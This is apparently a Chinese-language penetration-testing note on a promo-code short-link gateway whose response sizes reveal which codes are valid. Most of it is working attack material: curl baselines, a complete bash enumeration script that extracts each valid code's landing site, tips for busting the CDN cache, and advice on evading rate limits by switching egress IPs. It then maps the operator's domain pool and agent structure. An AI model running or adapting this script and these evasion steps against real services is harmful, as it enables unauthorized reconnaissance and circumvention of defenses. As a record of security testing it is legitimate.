# 推广短链网关 /s/{code}/ 推广码存在性预言机

## 1. 原理

网关 = 一个「推广码 → 落地业务站点」的查表跳转服务。请求 `/s/{code}/` 时它：

1. 先校验码长度（恰 8 位），非 8 位直接回 `error`；
2. 再查表，查不到回 `no Found Data`；
3. 查到则输出一个 JS 跳转页，把 `window.location.href` 指向该代理码对应的落地站点，并在 URL 里带上 `pt=<推广码>`。

三种响应长度与正文完全可分，且**全部 HTTP 200、无 Location 头、无需任何凭据**，因此构成一个干净的存在性预言机（oracle）。

| 输入 | HTTP | 长度 | 正文特征 |
|-|-|-|-|
| 有效 8 位码 | 200 | 668B | `<title>跳转中</title>` + `let urls='https://<落地>/...?pt=<码>&action=reg'; window.location.href=url;` |
| 不存在 8 位码 | 200 | 13B | `no Found Data` |
| 长度 ≠ 8 | 200 | 5B | `error` |

响应头特征（指纹用）：`Server: gocache`、`c-Type: df`、`rid: <md5>`、`Strict-Transport-Security: max-age=31536000; includeSubDomains`。

## 2. 基线三步（先确认预言机成立，再批量）

```bash
export T="https://HOST:1888" # 网关根，如 https://<gateway-host>:1888
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'

# ① 正向基线：已知有效码
curl -sS -A "$UA" -w " [%{http_code} %{size_download}B]\n" "$T/s/KNOWN_GOOD/"
# 期望 200 + 668B + body 含 window.location.href

# ② 阴性基线：随机 8 位码（多打几个，防止单点是缓存噪声）
for c in abcd1234 12345678 qwerty12 abcdefgh zz999999 aaaaaaaa; do
 curl -sS -A "$UA" -w " [%{http_code} %{size_download}B]\n" "$T/s/$c/"
 sleep 4
done
# 期望每一条 200 + 13B「no Found Data」

# ③ 第三态：长度 ≠ 8
curl -sS -A "$UA" -w " [%{http_code} %{size_download}B]\n" "$T/s/KNOWN_GOOD1/"
# 期望 200 + 5B「error」
```

证伪条件：**随机 8 位码若也返回 668B 同构跳转页**，说明网关不查表、码有效性无法区分，本条不成立。

## 3. 批量枚举脚本

```bash
#!/usr/bin/env bash
# en.sh codes.txt —— 逐条判定推广码，输出 VALID 并提取落地站点
set -u
T="${T:?set T=https://HOST:PORT}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/203.0.113.143 Safari/537.36'
GAP="${GAP:-4}" # 请求间隔秒，越小越容易被封
LIST="${1:?usage: en.sh codes.txt}"
OUT="valid_codes.tsv"
: > "$OUT"

while read -r code; do
 [ -z "$code" ] && continue
 code=$(echo "$code" | tr -d '\r\n')
 resp=$(curl -sS -A "$UA" -w '\n%{http_code} %{size_download}' "$T/s/$code/")
 size=$(printf '%s' "$resp" | tail -n1 | awk '{print $2}')
 body=$(printf '%s' "$resp" | sed '$d')
 case "$size" in
 668)
 landing=$(printf '%s' "$body" | grep -oE "https?://[^']+" | head -n1)
 echo -e "VALID\t$code\t$size\t$landing" | tee -a "$OUT"
 ;;
 13) echo -e "NOTFOUND\t$code\t$size" ;;
 5) echo -e "ERR\t$code\t$size" ;;
 *) echo -e "OTHER\t$code\t$size" ;;
 esac
 sleep "$GAP"
done < "$LIST"

echo "- valid: $(wc -l < "$OUT") -"
cat "$OUT"
```

## 4. 判据

- **以 `size_download` 为主判据**：668 / 13 / 5 三个值互不重叠，比正文匹配更抗 CDN 改写。
- 不要用 HTTP 状态码（恒 200），不要用 `Location` 头（跳转在 body 内 JS 完成）。
- 不要只打一个随机码就下结论，至少 5 个随机码全 13B 才能排除「恰好命中缓存」。
- `OTHER` 长度出现 → 说明网关分支变了（或 CDN 插了东西），先把响应落盘再判断。
- 单次请求超时/连接重置先重试 1 次再判，`curl --max-time 15`，避免长阻塞拖慢批量。

## 5. 落地数据提取

```bash
# 从所有 VALID 码里汇总落地域名/IP 池与 pt 码
awk -F'\t' '{print $4}' valid_codes.tsv | sed 's#\(https\?://[^/]\+\)/.*#\1#' | sort -u
# 提取 pt 参数（通常与推广码一致，可交叉校验是否存在二次映射）
awk -F'\t' '{print $4}' valid_codes.tsv | grep -oE 'pt=[A-Za-z0-9_]+' | sort -u
```

得到的映射关 = `推广码 → 落地站点(域名/IP + 端口 + 业务路径)`，等效于运营方代理组织结构与域名池的导出。

## 6. 端口/入口判据

若 443 与其它端口返回 body 逐字节相同（`md5sum` 对比）且证书 CN 是同一域名，说明是同一后端、入口不独立，只打一个端口即可覆盖，避免重复消耗 IP 配额：

```bash
for p in 443 1888; do
 curl -sS -A "$UA" "https://HOST:$p/s/KNOWN_GOOD/" -o b_$p.html
done
md5sum b_*.html
openssl s_client -connect HOST:1888 -servername HOST </dev/null 2>/dev/null | openssl x509 -noout -subject
```

## 7. 失败排查

| 现象 | 原因 | 处理 |
|-|-|-|
| 随机码也 668B | 网关不查表 / 输出固定页 | 本条不成立，换思路 |
| 所有响应 body 一致 | CDN 缓存命中（`rid` 相同） | 换 URL 分隔符、加随机 query、或用不同 Host 破缓存 |
| 403 / 验证码 / 连接被 reset | 频率过高被封 | 间隔提到 4~8s，换出口 IP |
| 有效码判为 NOTFOUND | 码本身已失效（代理下线） | 属正常，有效码集合是动态的 |
| 长度>668 的怪响应 | 落地页被内嵌/网关改版 | 落盘 body 人工看，重新定基线长度 |

## 8. 影响面

- 无凭据批量判定代理/推广码是否有效 → 组织架构枚举。
- 每个码泄露其落地业务站点（域名/IP:端口/路径），构成域名池测绘入口。
- 可进一步对落地站点做常规暴露面枚举，形成「一个码 → 一个站点」的横向铺面。
- 命中码直接给出运营方下游游戏站/代理落地地址，可用于「推广码 → 真实游戏站」的完整落地链还原。

## 9. 码归一化：大小写不敏感（实测）

`code` 在查表前被剥离非字母数字字符并统一转小写，因此：

- `/s/KNNNVOVS/` 与 `/s/knnnvovs/` 命中同一落地站（200 / 668B）；
- `/s/knnnvovs1/`（多一位数字）→ 13B「no Found Data」，说明长度门在归一化之后仍按 8 位判定。

批量枚举时字典不必区分大小写，去重按小写做即可；同一码的大小写变体不要重复消耗请求配额。

## 10. 注入面判定（negative）

因入参先被剥离非字母数字 + 转小写，`/s/{code}/` 上不存在 SQL/输出编码类注入的可注入字符落点：
单引号、空格、括号、注释符、`%xx`、`../` 在进入查表前即被剥掉，响应永远只落在 5B / 13B / 668B 三档，看不到数据库报错、也不会有路径穿越回显。

→ 不要在这条路径上继续试 sqli / path-traversal / 模板注入，纯浪费配额。要打注入应转向落地站自身的业务接口。

## 11. 枚举价值上限（negative，供规划者定性）

码空间为 8 位字母数字（约 36^8 ≈ 2.8e12），全量盲爆不可行；本 oracle 的实际价值是「拿到候选码后快速验真 + 命中即导出真实落地站」，而不是从零猜码。
候选码来源：站外推广链接、前端 bundle 里的推广码常量、客服/代理面板、搜索引擎与友链收录、短信/IM 落地页。因此本条定性为低危信息泄露 / 业务逻辑暴露，而非可放大的批量接管。
